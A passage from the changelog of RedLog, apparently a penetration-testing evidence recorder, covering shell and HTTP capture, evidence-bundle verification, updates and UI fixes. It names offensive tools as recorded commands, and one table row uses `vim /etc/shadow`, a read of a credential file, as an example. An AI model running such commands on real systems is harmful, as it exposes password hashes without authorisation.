  `space-y-section` and the nine page containers use them: comfortable is 16px
  padding and a 12px block gap, tight is 10px and 8px. A test pins "declared but
  never read", which is the failure this hid behind.
- Every interactive target now meets the 24x24 floor: 141 of 861 were under it.
  The worst was Settings' checkbox row — the highest-frequency controls
  (clipboard sampling, file watching, loot rules) were the smallest targets at
  20px tall — which now use a shared CheckRow with a 32px row. Terminal tab
  close/restart, the timeline's help/zoom controls and event-dot hit area, the
  narrow status-bar HUD toggle and the HUD sliders were raised too. An Electron
  assertion measures this across every view at five size/zoom combinations.
- The copy rule's layout half was measured and closed: nested cards, heading
  plus repeating paragraph, icon buttons whose tooltip is their accessible name,
  and hints opening with a state restatement were each scanned across the whole
  renderer. Every candidate was legitimate, so no product change — the findings
  are recorded in the gate and AGENTS.md so the ground is not re-dug and no
  layout gate is added that the data does not support.
- The copy gate now runs against both locales, and the Chinese side showed two
  defects the English side did not: two artifact failures that named neither
  of two different problems (a file over the 200 MB limit, and a full disk),
  and a project-card label that read exactly like the violation counter on the
  status bar. Both now say which.
- The copy gate is mutation-tested: each of its five rules is proven to fail on
  an injected violation. Two of them did not, and are now fixed — the
  duplicate-key rule had only compared descriptive keys, and the tooltip rule's
  scanner never matched a plain `{t('key')}` body. The repaired rules found a
  duplicated "open the timeline at this moment" string and a button whose
  tooltip repeated its own label word for word.
- The AGENTS.md copy rule is now a gate: `test/ui-copy.test.ts` fails on the
  same explanation stored under two keys, a descriptive key nothing renders, a
  hint that only repeats its label, a tooltip that repeats the visible text, and
  a helper line over three sentences that is not an allow-listed warning. It
  found six dead `settings.hookWatchPaths.*` strings left behind when AI capture
  moved to per-project authorisation, a bookmark hint that repeated the status
  already on screen, and a duplicated keyboard-shortcut label — all removed.
- UIUX audit fixes: the HUD text-size slider has an accessible name and reports
  its step as its value (it had none); loot rules show what they match as text
  instead of only in a tooltip a keyboard cannot reach; and an AI integration
  that is not installed no longer tells the operator to "start the AI tool,
  then reopen this project" — advice that records nothing. That step now
  appears only on a row that can read the transcript folder.
- The transcript toolbar wraps instead of clipping its kind filters and its
  order/copy buttons, which ran off the right edge at 800×600. Narrow, the
  status bar keeps its IP-safety and scope dots and moves the words to
  `sr-only`, so the HUD toggle no longer falls outside the bar at 200% zoom.
  Nothing changes on a wide window.
- WSL diagnostics now read the script's own `✓ / ✗ / !` output instead of a
  `[PASS] name: message` format it never printed. A failing check used to be
  recorded as a passing `info` row and shown green; `✗` is now a failure, `!` a
  warning, ANSI is stripped, indented remediation stays with its check, and an
  unrecognised line is a warning rather than a pass. The panel shows the status
  word to screen readers, not colour alone.
- Plugin contribution results now cover every kind, not only loot and redaction.
  Target extractors, command tags, event types and capture entries report how
  many rules took effect and name each rejected one with its reason (bad regex,
  unknown strategy, missing field). A manifest that loads is no longer presented
  as every rule in it working; a broken rule does not disable the rest of the
  plugin.
- A capture source now says everything about itself in one place: whether its
  integration is installed on this computer, whether it is recording for this
  project, what it reads, and when it last delivered something. The
  last-delivered line comes from the same capture-health snapshot the
  dashboard's capture card reads, so the two screens cannot disagree.
- Changing an AI source's working directories while it is recording now stops
  recording on purpose and says so: the row states that the scope changed and
  the project checkbox becomes the single action that confirms the new range.
  A source that was never recording is not reported as a scope change.
- Removing a local capture integration asks first and names the consequences:
  every project on this computer stops recording that source, and the records
  already captured are kept.
- Optional sources are labeled Other capture sources. Inactive AI integrations
  link directly to plugin settings; configured directories retain an explicit
  not-enabled cue until project recording is selected. Navigation never enables
  recording. Plugin settings use the available width instead of the shared
  900px form limit, including at compact window sizes.
- Repeated Enter/click cannot create duplicate projects while creation is
  pending. Failed creation preserves the name and permits retry.

- HTTP capture port edits now stay as drafts until Enter or blur validates
  them. Invalid input stays visible and leaves the last valid setting in use;
  managed browser proxy URLs follow only a valid committed port.
- External capture settings now retain the producer's running state, distinguish
  failed reads from stopped sources, and offer retry without hiding the source.
- HTTP capture actions use Start/Starting/Stop/Retry consistently in setup and
  Settings. Pending actions cannot be double-submitted; a rejected reply
  triggers a status check rather than replaying the action.

- The HUD click-through recovery shortcut also works inside RedLog's main and
  HUD windows if the global shortcut is not delivered. It only turns
  click-through off; repeated delivery never turns it back on.

- AI capture integrations are now individually optional and uninstalled by
  default. Install Claude Code, Codex or OpenCode capture in Settings ▸ Other capture
  sources ▸ AI Agents, select project working directories, then explicitly
  enable recording. Empty paths do not authorize capture. Existing sessions
  begin at their observed connection boundary; history is not silently imported.
  Disabling/uninstalling stops primary and auxiliary watchers and preserves
  evidence. Reinstalling requires fresh project activation. The old bundled AI
  preset, Codex shell wrapper and global watch-path API were removed.
- Fixed transcript discovery ignoring its own hidden .codex/.claude root and
  non-JSONL intermediate directories. Fixed a delayed modal-opening focus action
  stealing focus from an attachment while its export preview was recalculated.

- 匯出改為單一視窗，範圍、格式、目的地、政策與附件可在原地調整；換格式不再切成整個專案。保留真實 ExportPlan 預覽與錯誤重試，較早返回的預覽不會覆蓋新的選擇。

- Small HTTP text bodies already stored on an event now open in full without a
  second load action; capture truncation warnings remain visible. Bash setup
  now describes its automatic ordinary-command output capture, and the export
  scope option describes the requested masking policy rather than claiming
  that masking has already happened.

- Updating by hand (macOS and Linux) is described as what it is, per platform,
  instead of one generic line. Going to the download page no longer counts as an
  update: it no longer writes an "update pending" mark into the project or
  contacts the timestamp servers, and About keeps saying the update is not
  finished until the running version is the new one (a newer version than the
  one aimed for also counts). Settings ▸ About has a switch for the check at
  launch; it is on by default, air-gap still prevents the check either way, and
  pressing "Check for updates" always works.

- An update restart no longer goes ahead when RedLog could not write its own
  record of the pause: it says so and offers "Try again" or "Cancel", leaving
  terminals, the proxy and recording as they were. An unreachable outside
  timestamp is told apart from that and never blocks; in air-gap mode the
  restart makes no request at all (it used to contact the timestamp servers).
  After the update, the first launch writes whether it worked, judged by the
  version actually running, into the project that was open, and says once that
  terminals and proxy connections from before the restart were ended and are not
  resumed.

- Settings ▸ About now says where updating stands: how this install updates, what
  the last check found and when, download progress with a cancel, and a
  downloaded update that stays findable with its own "Install and restart"
  button. A check that failed, or a release with no installer for this computer,
  is no longer worded like "up to date" (there are separate messages and a link
  to the download page), and air-gap says it made no request and where the
  setting is. A second press while a check runs does nothing new. Results that
  nobody has to decide on no longer pop a dialog.

- The built-in terminal no longer opens without running a shell when node-pty's
  `spawn-helper` has lost its execute bit (macOS, after an install with scripts
  off or a copy that drops modes). The first terminal start now restores the bit
  instead of failing with `posix_spawnp failed` and recording nothing. The README
  also says what to run when `npm run dev` reports `Electron uninstall`.

- Output that a background command prints after its prompt returned is kept once
  and travels with the command. A chunk the relay resent because our reply was
  late is no longer stored twice, an export that includes the command now
  includes that output (the Timeline hides it, so a filtered export used to
  drop it), and marking the command "do not export" holds back its later output
  too.

- The Transcript lists the newest step first. "Load older" and its retry now sit
  below the list, where the older steps appear. "Copy as Markdown" still reads
  oldest first, like a document.

- The Dashboard's "Capture setup" button opens Settings ▸ Capture sources
  instead of reopening the first-run guide. The guide is for the first
  connection; looking at, changing or repairing a source later goes where each
  source lives.
- Updates no longer restart RedLog on their own (Windows, where in-app update
  exists). Downloading and restarting are two separate choices: the download
  runs in the background and ends with "ready"; installing is a second action
  that lists what the restart will end (built-in terminals, the managed proxy,
  recently active outside terminals), defaults to "Later", and asks again if
  that list changed while the question was open. The always-on-top progress
  window that could not be closed is gone. Checking again while an update is
  downloaded goes straight to the install question. macOS and Linux still open
  the release page.

- The terminal row says what it heard, not what it promises. Instead of "Your
  own terminal is included · commands and their output", it reads e.g. "Zsh ·
  last command 21:10 · last output 21:09", or says no command output has been
  recorded yet. A command with no `shell` field (an adapter too old to report
  it) stays in the record for reading but no longer counts as proof that any
  shell works: nothing in it says which adapter sent it.

- The Transcript shows what a background command printed after its prompt came
  back inside that command's own block. Nothing extra is said while the output
  is whole; the block's line says so only when output is still arriving or
  bytes were not kept. The Transcript also stops counting those follow-up rows
  against its page of shell events.

- Search: a match inside what a background command printed after its prompt came
  back now shows, and opens, the command itself. It used to list the follow-up
  rows, which the Timeline hides, so opening one landed nowhere; several hits in
  one command are now one row.
- The HUD has a switch: Settings ▸ HUD ▸ "Open the HUD when a project starts".
  On by default, so nothing changes unless you turn it off; off keeps it hidden
  until you open it from the status bar or the menu bar icon.
- Bash now records a subshell or group line such as `( make; ./run )` or
  `{ a; b; }`. The DEBUG trap does not follow those, so they left no record at
  all. The adapter notices at the prompt that the history number moved by one
  while nothing was started, and writes the line with its exit code and
  `output_disposition: not-captured` (the output went to the terminal). Lines
  hidden from history (`ignorespace`, `ignoredups`) are still unrecorded, and
  function definitions stay out of the record.
- Bash records what a command prints, not only the command and its exit status.
  The adapter does what the zsh adapter does in `preexec`, in bash's DEBUG trap:
  stdout and stderr go through the same per-command relay for the length of the
  command and are put back at the prompt. Works on macOS's bash 3.2 (fixed
  descriptors 7-9, no `exec {fd}`, no `sleep` in the trap). Found while building
  it: the relay inherited a pipeline's pipe from the DEBUG trap and hung
  `echo x | cat`; it now closes every descriptor past stderr when it starts.
- A command that leaves a job running in the background no longer loses what the
  job prints. The prompt comes back at once (the relay stops waiting for the
  job); the relay keeps showing the output in the terminal and records it as
  follow-up `command_output` rows tied to the command by id, with a final row
  that counts anything it could not keep. The command's `command_end` says
  `partial` / `late_output`. The Timeline hides the chunk rows and the command's
  detail shows them under "Background output", running or finished. Bash and zsh.

## v0.18.3 — 2026-10-16

- Consolidate test coverage owners and current test/install walkthroughs. Remove
  duplicate startup/package-text checks, historical plugin-file absence checks,
  repeated contrast assertions and an obsolete permanently skipped HUD case.
  Keep manifest validation, actual installed verifier checks and recording regressions.

- Recheck PTY readiness after observing command completion before closing the
  retained slave copies. A previously empty poll could be stale if a command
  wrote and finished while the recorder was descheduled, still losing output
  on macOS. A deterministic scheduling regression covers that exact window.
- v0.18.2 was published, then marked prerelease after this remaining loss was
  found by native CI. It is superseded; its original tag and evidence remain.

## v0.18.2 — 2026-10-16

v0.18.1 was tagged but its macOS recording tests blocked publication; no
installers were released. This version includes that preparation and the fix.

- macOS automatic Zsh capture retains its PTY slave copies until command
  completion and drains queued output before closing them. Short commands
  no longer lose stdout/stderr when macOS flushes the final closed slave.
  A deterministic real-PTY regression covers the fast-close handover.

- Official installation uses Windows NSIS, Debian/Kali/Ubuntu DEB and macOS
  DMG. Windows portable and Linux AppImage distribution are retired; the
  macOS app ZIP remains a supplementary archive. Every supported platform is
  required for release, and a gate checks the complete versioned asset set.
- Builtin terminal capture initializes before operator input, so the first
  command after a fast shell prompt is no longer silently missed.
- Dependency installation tolerates bounded slow downloads, shows elapsed
  waiting, and supports cancellation/retry. Leaving, reloading or quitting
  stops only its owned install process tree.
- Verification fixtures stop only their own relay PID; parallel tests no
  longer kill each other's recorders. Time-range fixtures also work at midnight.


- Built-in terminal panes, running jobs and bounded scrollback survive project
  switches. Each project owns a separate hashed recording; the picker keeps
  panes reachable and visibly unrecorded. Late command completions use origin
  locators without foreign evidence links. External shell pins remain intact.
- Creating the same operator in another project reuses its signing identity;
  it no longer overwrites the key and invalidates other projects' signatures.
- Filtered export rejects malformed predicates and freezes included attachment
  content, including equal-size edits, as well as the selected event snapshot.

- Capture setup prepares missing tools before proving recording. Prepared
  hosts advance automatically; installation failures retain retry, the exact
  manual remedy and prerequisite. Command/HTTP cards share this install entry.
- POSIX recorders keep PTY masters open after transient EOF/EIO until the
  command boundary is confirmed, preserving later output and writable streams.
  Suspended jobs can resume after an incomplete drain without their output
  terminal being closed by cleanup.

- Offline POSIX events use unique spool files on macOS as well as Linux;
  multiple events in one second no longer overwrite command output or exits.
- PowerShell offline events also have unique file IDs; events in the same
  millisecond cannot overwrite each other. Bash startup does not advertise
  the Zsh-only `redlog status`/`redlog stop` commands.
- HTTP dependency installation keeps failures and the manual remedy in the
  setup card, and checks that the tool is actually available before reporting
  success. `stty` operates directly on the controlling terminal.
- Managed HTTP stays starting until its owned addon answers a private readiness
  probe; process liveness and buffered console text no longer count as running.
  Cold starts have a bounded 30-second window. A timed-out owned process is
  stopped with a visible reason before retry; checks do not enter the evidence.

- Existing projects can reopen capture setup from Dashboard → Capture Health → Capture setup without clearing their evidence.

- Embedded Zsh commands retain their built-in terminal source when auto-relayed, so their recording links and capture health stay attached to the pane.

- WSL diagnostics distinguish the 10-second startup timeout from script failure, preserve completed checks, and suggest starting the distro before retrying.

- Evidence bundle verification distinguishes a filtered/masked projection from
  a complete source chain. Policy omissions no longer look like broken links;
  delivered counts, identities, files and eligible original row hashes are
  checked. Manifest checksums are verified, and projection limits are explicit.
- POSIX events identify the executing adapter, rather than the login shell.
  Standalone event senders use an inherited adapter identity or report unknown.
- A stale native RedLog directory under WSL no longer shadows the Windows
  profile; a bounded health probe preserves an actually running native app.

- **A command that printed a lot left no record of having finished.** Terminal
  capture handed each `command_end` to the next step as a single argument, and
  Linux limits one argument to 128 KiB while the recorder keeps up to 8 MiB per
  stream. Past roughly 110 KB of output the hand-off failed, the failure was
  swallowed, and nothing was sent or spooled: the row had a start, no end, no
  exit code. The commands that crossed it were the long ones — a full port scan,
  a directory brute-force, a dump. The event now travels in files, byte for byte
  as before, and a spooled copy keeps the whole body for replay.

- **Export carried the time window, not the filter.** The HTTP view built its
  export subset from the oldest and newest *loaded* row's timestamps, so method,
  status and text predicates were dropped on the way out: unrelated traffic
  inside that window went into the artifact, and matches past the loaded page
  did not. Export now carries the investigation's actual conditions and
  re-reads them against the recorded events — every page, not the one on
  screen — and names those conditions in the preview before anything is
  written. Controls that only change presentation (sorting, collapsing, lane
  visibility, highlighting) are no longer mistaken for a selection, and a
  bundle that carries less than the whole chain says so in its manifest.

- **A command typed into your own terminal is now recorded with its output,
  with nothing typed in front of it.** `redlog-run nmap -sV host` has worked
  for releases and gets used a handful of times per engagement, because nobody
  mid-engagement remembers a prefix — and the commands worth having are the
  ones typed without thinking about the logger. Enrol a terminal from the
  capture card and the prefix is gone.

  The shell's own stdout and stderr are diverted through a relay and put back
  before the next prompt. The command itself is launched by nothing new: it
  keeps the terminal, its stdin and its job control, so `nc` can still be
  suspended and `vim` still works. If anything in the setup fails the
  descriptors are left alone and the command runs unrecorded — not recorded is
  bad, a wedged prompt is worse.

  Three things that used to look identical now read differently, because an
  empty `stdout` marked `complete` is a claim a reader will believe:

  | What you ran | What the record says |
  |---|---|
  | `nmap -oN scan.txt` | `redirected` — the output went to a file |
  | `vim /etc/shadow` | `interactive` — metadata only, by design |
  | the relay could not start | `not-captured` — and why |

  Output over the inline threshold is kept whole in the body store rather than
  truncated: every command is relayed now, so `nmap -A` and `ffuf` reach the
  old 100 KB bound routinely, and a cut-off scan is the evidence you most
  wanted. Nothing in a command's output decides where a record begins, ends or
  belongs — every identifier is minted out of band, so a target cannot write
  RedLog's evidence by printing something that looks like it.

  A recorded command sees the same terminal an unrecorded one does. The first
  cut handed commands a pipe, so `ls` printed one name a line with no colour,
  `isatty` was false and Python's `get_terminal_size()` failed — all of it only
  with RedLog on. Commands now get a pseudo-terminal for stdout and stderr
  (stdin and job control are still the real terminal's) and the stored text is
  the readable version: colour removed, a redrawn progress line reduced to
  where it ended. One thing is different on purpose: a pager the command would
  start (`git log`, `man`) is switched off while it runs, because a pager takes
  its keyboard from stderr and would sit there drawing a page. `echo $PAGER`
  typed on a recorded line therefore reads `cat`.

  The capture card now tells **installed** from **working**: the third state is
  a command that actually arrived from a terminal that is not one of RedLog's
  own panes. Uninstalling leaves `.zshrc` byte-identical, which it did not
  before.

- **Lane visibility moved onto the lanes, and "chain alerts" stopped counting
  things that were not.** The toolbar chip counted every badge on the timeline
  — clock anomalies, session recovery, retention deletions, scope violations,
  subagent turns — and called them chain alerts, so a sound chain could read as
  nineteen integrity faults. A real chain fault already stops you with a banner
  across the panel. The chip is gone.

  The seven lane chips sat in the top right and controlled rows on the far
  left, and with every band collapsed — the default — clicking one changed
  nothing on the track at all. Those gestures now live on the lane labels, on
  the row they control: click to hide, Alt-click to solo. Three things had to
  be fixed first: expanding a band no longer replaces it (the grouping stayed
  put instead of vanishing the moment it gained children), a hidden lane keeps
  a struck-through row so the control that hid it can bring it back, and
  collapsing a band no longer re-absorbs a hidden lane's events and silently
  undoes the hide.

  Also: the notice shown when traffic cannot be attributed to a command told
  Windows operators to enable the process pack, which does not run on Windows.
  It now names a remedy that exists on each platform, or says plainly that
  there is none here yet.

- **The causal links were being computed and then thrown away.** The backend
  has returned a finding's whole causal component — events *and* the edges
  between them — since v0.6.89.5. The renderer kept the ids for dimming the
  track and discarded the edges, so the only structure on screen was one hop
  up and one hop down, as chips. The event inspector now has a **Causal
  graph** section that draws the component: what produced this event, what it
  led to, and the shape between. Clicking a node opens that event. A cause
  that retention removed, or that was never written, is drawn as an explicit
  placeholder rather than as the end of a chain — nothing can tell those two
  apart, so the graph does not guess. Collapsed by default: it costs a query,
  which should not happen just because a row was selected.

  A branch of three is already 658px wide and the inspector is 387px docked
  right, so anything past a two-way branch had to be read sideways through a
  column too narrow for it. **Enlarge** opens the same graph in a dialog about
  three times the width. Scaling to fit was the alternative and it fails on
  type: 658 into 387 is 12px text at 7px, and it would shrink exactly as the
  chain grew.

- **Every evidence bundle made from the Export menu failed its own
  verifier.** The menu previews a plan and then exports against the plan's
  snapshot. That path wrote the last event's own hash as `chainHead.hash` in
  the manifest. The unplanned path, the chain anchors and `redlog-verify.py`
  all use `sha256(lastHash || eventCount)`. So `verify.sh` / `verify.cmd` on
  an untouched bundle reported `Chain : INTACT` and `Chain-head match : NO`,
  and exited 1. The #226 Windows smoke test found it. The head formula now
  lives in one place, `chainHeadHash()` in `src/core/chain-anchor.ts`, and the
  snapshot path uses it.

  Why the tests missed it:
  - the one test that ran the Python verifier exported without a snapshot,
    on an empty chain, where the head check does not apply;
  - another test asserted the bare hash as the expected value.

  `test/bundle-export.test.ts` now runs the verifier on a planned bundle and
  an unplanned one, on a non-empty chain.

  **Bundles already exported from v0.18.0 through the Export menu** show
  this mismatch even though their events are intact. Export again after
  upgrading to get one that verifies.

- **One palette, and a smaller Timeline.** A UI/UX pass, third batch:
  - *Colour*: about 200 colour classes named shades the theme never set,
    such as `red-200`, `amber-900`, `indigo-*` and `blue-*`. They fell back
    to Tailwind's stock palette, which is brighter than RedLog's. Every
    shade in use is now derived from the theme's own hues. The Timeline's
    and Transcript's inline hex colours now come from the same tokens.
    `test/design-palette.test.ts` fails when a new class uses an undefined
    shade, or when a component outside the canvas and terminal code writes
    a hex colour.
  - *Timeline*: the event list and the detail panel moved out of the
    2,900-line `Timeline.tsx` into `components/timeline/`, and receive
    everything as props. The file is now about 2,600 lines, and neither
    part can read a Timeline value before it is declared, the bug that has
    crashed this file twice.
  - *Buttons*: three "+" buttons (the scope list, the VPN pattern and
    settings lists) had no accessible name. They now use `IconButton`.
    `test/button-names.test.ts` fails on any icon-only button without one.

- **A bookmark could record an address nobody had just read.** When the IP
  lookup had failed, or air-gap mode was on, the IP producer still held the
  last address it had read. A new bookmark saved that address as its external
  IP, and the detail pane showed it under "Auto-captured Context" as the
  address in use. A bookmark made without a current reading now records the
  address as `lastKnownExternalIP`, with the time that address was last read.
  The pane shows it as "Last known IP (read …)", and `externalIP` is set only
  from a current reading. Existing bookmarks are not rewritten. The producer
  now dates its stable address (`externalReadAt`): a read that returns an
  unconfirmed new address does not move that date. See
  `test/bookmark-egress.test.ts` and `test/bookmarks-view.test.tsx`.

- **The skill's mandated first call had nothing to bind to.** The
  `redlog-pentest` skill tells the agent to call `redlog_session_register`
  on its first turn — the call that opts a session into capture so RedLog
  tails only explicitly registered sessions, not every Claude Code session
  on the machine — and, if it errors, to stop calling RedLog tools for the
  rest of the session. But `redlog_session_register` shipped only as an MCP
  tool; when the MCP server was removed it went with it, while the skill and
  the `/api/session/register` endpoint stayed. So the agent's very first step
  failed and it abandoned the whole control plane. The tool is now exposed on
  the two surfaces that remain — `docs/codex-tools.json` (18 → 19) and
  `shell/redlog-agent.sh` (defaulting `session_id` to `$CLAUDE_SESSION_ID`)
  — and both `/api/session/register` and `/api/session/registered` are now
  in the endpoint table. New `test/agent-tool-surface.test.ts` fails if the
  skill ever names a `redlog_*` tool that no interface defines. (#241)

- **mitmproxy is now one click, not a command to copy.** Spec 019 made HTTP
  capture auto-start the managed `mitmdump`, but installing mitmproxy was left
  out (Spec 019 out-of-scope; Spec 036 shipped only a copyable
  `uv tool install mitmproxy`). The first-run HTTP card now runs that install
  itself: a general dependency installer (`core/dependency-install.ts` decides
  run / needs-prereq / manual, `main/services/dependency-installer.ts` spawns
  it under the operator's widened PATH, `runtime:install` IPC) drives it, with
  mitmproxy as the first dependency wired in. RedLog only runs an unprivileged
  installer whose own tool is present: a `sudo` remediation stays manual, and
  **when uv itself is missing the card points at uv rather than failing** — it
  does not try to install uv. The copy-the-command fallback is gone. New unit
  tests cover the plan and the spawner; the first-run card's test now drives
  the install button and the uv-missing path.

- **Every request in the timeline was unattributed, and not because RedLog
  could not tell.** `socket-attribution.ts` joins a request's source port to
  the pid that opened it and on to the shell command that owns that pid,
  writing the result into `_causes` so a request links back to the `sqlmap`
  or `curl` that made it. It is designed, documented and unit tested — and
  the mitmproxy addon only ever sent `source_addr` on DNS events, never on
  HTTP, WebSocket or raw TCP ones. With no port to look up the join returned
  nothing, every time, so attribution shipped working for lookups and
  silently not for requests. Same shape as the DNS hook-name bug: a correct
  consumer reading a field no producer wrote.

  Attribution still needs the connection monitor running to observe the
  socket, and it stays best-effort — a request that cannot be attributed is
  recorded anyway, without the edge.

- **Screenshots show what you were looking at, not RedLog.** A UI/UX pass,
  second batch:
  - *Capture*: pressing ⌘⇧M in another app used to bring RedLog forward and
    then photograph the marker dialog. It now takes the frame first, and the
    marker uses that frame when saved; a cancelled marker writes nothing.
    Captures started inside RedLog (Screenshots page, palette, title bar)
    hide RedLog's windows, HUD included, for the moment of the grab. The
    display under the cursor is captured, not always the primary one.
  - *Evidence entry points*: the title bar has screenshot and add-file
    buttons beside + Mark. There is a global ⌘⇧2 / Ctrl+Shift+2
    screenshot. Files dropped on the window are offered as evidence after a
    confirmation that lists them, and dropping a file no longer navigates
    the window away.
  - *Export*: the preview opens as a dialog instead of a 280px menu. A
    failed export keeps the preview and offers to recalculate and try again.
    A finished export offers "Show in folder".
  - *Navigation*: after jumping to the Timeline from a target, finding,
    search or bookmark, "← Back to …" (⌘[ / Alt+←) returns you there. The
    Timeline's `/` box is labelled a highlight, because it dims events and
    removes none, unlike the filter bar above it.
  - *Dialogs and accessibility*:
    - The help dialog, the screenshot viewer and the plugin consent dialog
      now keep focus inside them and close on Escape.
    - The plugin consent dialog is a security decision, so a stray click
      outside no longer dismisses it.
    - The screenshot viewer shows each shot's time, trigger and SHA, and
      steps to the previous or next shot.
    - Icon-only buttons now have accessible names.
    - `text-faint` is brightened to 4.5:1 on every surface.
- **Failures are reported, and a failed read is never shown as safe.** A
  UI/UX pass over the renderer, first batch:
  - *New marker*: a failed save used to leave the dialog stuck on "Saving…".
    It now keeps your draft, says it failed and lets you save again. A saved
    marker is confirmed, and a failed screenshot is reported on its own. A
    stray backdrop click no longer throws away a typed title or notes. The
    severity buttons expose `aria-pressed`, and the fields have labels.
  - *Scope*: when the violation count or scope configuration cannot be read,
    the dashboard and status bar show "unknown" with a retry, never a green
    "scope OK". The Targets page shows scope as unknown when it cannot read
    the rules, instead of treating every target as in scope.
  - *Targets and Screenshots*: a failed load shows an error and a retry
    instead of a blank page or a spinner that never stops. "Load more" can no
    longer get stuck.
  - *Setup*: every Copy button now says "Copied". A rejected "Start HTTP
    capture" shows the reason. A failed save of the terminal proxy setting
    puts the checkbox back. A failed environment check says so.
  - *Toasts*: a batch of successes no longer pushes an error off the screen.
    Adding several evidence files gives one summary plus one toast for each
    file that failed.
  - *範圍* appears in the sidebar as soon as a real out-of-scope hit exists,
    even with only one target.
  - *Command palette*: the highlighted item stays scrolled into view, and the
    list is announced as a combobox. Switching project writes pending
    settings first and reports a failed open instead of reloading anyway.
  - *Language*: terminal badges, dashboard sampling labels, transcript meta
    and file-picker titles no longer have hardcoded English. Hints now name
    settings pages that exist (not "Settings ▸ Data"), and zh-TW uses the
    fixed glossary terms. A test guards both.
- **The capture browser is silent when idle.** RedLog's own browser profile
  still sent 8 requests a minute to Google with nothing open:
  `accounts.google.com/ListAccounts` ×5, `android.clients.google.com/checkin`
  ×2 and `www.google.com/async/folae` (the omnibox AI Mode eligibility
  check), plus a preconnect to www.google.com. They went into the logged
  tier as if the operator had sent them. The profile now disables
  `PreconnectToSearch` and the `Aim*` features, and points the Gaia and GCM
  check-in endpoints at a reserved `.invalid` host that bypasses the proxy,
  so those requests never leave the machine. Measured through the capture
  proxy over 60 s idle: none. The operator's own pages, accounts.google.com
  included, and omnibox search are unaffected; only signing Chrome's profile
  itself into Google stops working. (#182)
- **Pick steps in the transcript and copy them with their provenance.** Each
  transcript step can now be picked as a **key step** or **failed attempt**,
  which records a marker citing that step's events. The step itself is never
  edited, and like every marker the pick is append-only. **Picked only** narrows
  the transcript to those steps, and **Copy as Markdown** then copies just
  them. Any single step can be copied on its own. Every copied step names its
  target, local time with UTC offset (plus UTC), event IDs and session, keeps
  newlines inside a fence its own backticks cannot close, and says whether the
  output is verbatim, only a preview in the record, clipped in this copy, or
  was not captured. `marker:create` accepts `causes` and `targetId` for this.
  No assessment, scoring or report generation is added. (#225)
- **Add a local file as evidence.** A loot file, a tool report or a pcap
  saved outside the watched folders never reached the record. The command
  palette's **Add evidence file…** copies the files you pick into the
  project's `artifacts/`, hashes the copy, and records a `file_transfer` /
  `artifact_added` event with the hash, original path, size and mtime. The
  evidence bundle carries each file only with the event that added it, lists
  it in the preview so it can be left out, and drops it under scope masking
  when its target is out of scope. A shell command that ran in the file's
  folder while it was written is listed as a possible relationship, not as
  its cause. Too large (over 200 MB), disk full, unreadable and duplicate
  files are each reported. RedLog reads only the files you pick. (#221)
- **Connecting your own terminal now checks output, not just the hook.** A
  verified shell hook records commands, never what they print. The connected
  screen now gives a canary, `printf '%s-%s\n' redlog-out <code>`: its
  output contains text its command line does not. Run through `redlog-run`
  or inside `redlog-session`, the screen says output was recorded and by
  which. Run plainly, it says only the command arrived. (#218)
- **`redlog-session` refuses to record inside another `redlog-session`.** The
  outer PTY already sees everything drawn inside it, tmux panes included, so
  a second recorder stored the same bytes twice. It now explains why and
  exits; `--nested` overrides it for a tmux server that outlived its
  session. (#218)
- **The evidence-bundle preview lists every file, and you can leave any out.**
  It used to give counts only, so there was no way to see which terminal
  recording or screenshot was about to be handed over, or to drop the one
  that held another host's session. Each file is now listed with its size and
  the targets tied to it. A recording that spans several targets, or none, is
  labelled as such: casts are never trimmed to scope, and exporting only
  target A does not make a session that also touched B A-only. Unticking a
  file resolves the plan again, so the fingerprint covers the choice. The
  manifest records what was left out and which targets each included cast
  spans. The source files are never modified. (#222)
- **Settings leads with the two core captures.** The first group was "What
  to record", with Commands, AI agents, the pack switches and Browser & HTTP
  side by side. It is now **Core capture** (Commands & terminal, Browser &
  HTTP capture) followed by **Other capture sources** (packs, screenshots and
  retention; AI agent monitoring). "Capture control" is renamed for what the
  page holds. (#228)
- **The README no longer promises more than RedLog records.** "Passively
  records everything" and "no manual note-taking required" are replaced by
  what is actually captured: command metadata from hooked shells, output
  only through the built-in terminal, `redlog-run` or `redlog-session`,
  HTTP(S) only through RedLog's proxy, and the optional sources. The
  first-run steps describe the current screen. (#226)
- **Closing a project could drop the last settings change.** The close
  button awaited `project.close()` and only then unmounted Settings, so the
  pending autosave reached main with no project open, was refused, and
  nothing said so. Pending saves are now written to the project before it
  closes; if one fails, the project stays open with the change on screen to
  retry. (#223)
- **Filter retry did not retry the scope.** The one retry button reloaded
  only the target and type menus, so a failed scope read stayed failed. It
  now re-reads the scope too. (#223)
- **Settings and filters under React.StrictMode (development).** Their
  "still mounted" flag was cleared on cleanup and never set again, so after
  StrictMode's mount–cleanup–mount the filters never loaded and saves never
  showed their state. The packaged app is unaffected. (#223)
- **A failed first read of Settings said "Loading…" forever.** It now says
  the settings could not be read and offers to try again. (#223)
- **Turning on "Host monitors" no longer starts clipboard sampling.** The
  clipboard had its own switch, but an unset switch counted as on, so
  enabling the pack to watch processes and connections also sampled
  everything copied on the machine. The clipboard now records only when it
  is ticked; process, connection and file monitoring still come on with the
  pack. The runtime, Capture Health and Settings read the same rule. **No
  migration:** a project that relied on the pack alone stops sampling the
  clipboard until it is ticked; one that ticked it keeps it. (#224)
- **HTTP capture was "verified" by traffic the operator never sent.** Any
  HTTP event counted, and the capture browser makes its own requests the
  moment it starts, so the check could pass before the operator's client had
  sent anything — and it could not tell HTTP from HTTPS. A check is now a
  request for a per-attempt code on `redlog.verify.invalid`, which the
  mitmproxy addon answers itself (nothing leaves the machine) and reports to
  RedLog instead of recording it as evidence. HTTP and HTTPS verify
  separately and say which client passed; the capture browser, which ignores
  certificate errors, is flagged as not proving the CA is trusted, and a
  client that refuses the certificate is named as such. The terminal check
  commands never use `-k`. (#220)
- **Removing CA trust could remove someone else's CA.** The untrust command
  removed "mitmproxy" by name on Windows and macOS, and on Linux RedLog wrote
  its CA to `mitmproxy.crt` — the name any other mitmproxy setup uses. Trust
  and removal now go by this CA's fingerprint (`certutil -delstore … <SHA-1>`,
  `security delete-certificate -Z <SHA-1>`, and a
  `redlog-mitmproxy-<fingerprint>.crt` file on Linux), and the CA's SHA-256
  is shown. "CA ready" now says only that the file exists. (#220)
- **First run no longer makes a web operator prove a shell first.** HTTP(S)
  appeared only after a command had been recorded, and then behind a "Web /
  Hosts / Both" question that turned two core captures into a choice of mode.
  Commands and HTTP(S) now sit side by side from the first frame, each with
  its own verification; a missing python3 or curl blocks only Commands, and
  the HTTP card can no longer be dismissed. "Core capture is ready" needs
  both. The operator can leave early, and the Dashboard's capture card keeps a
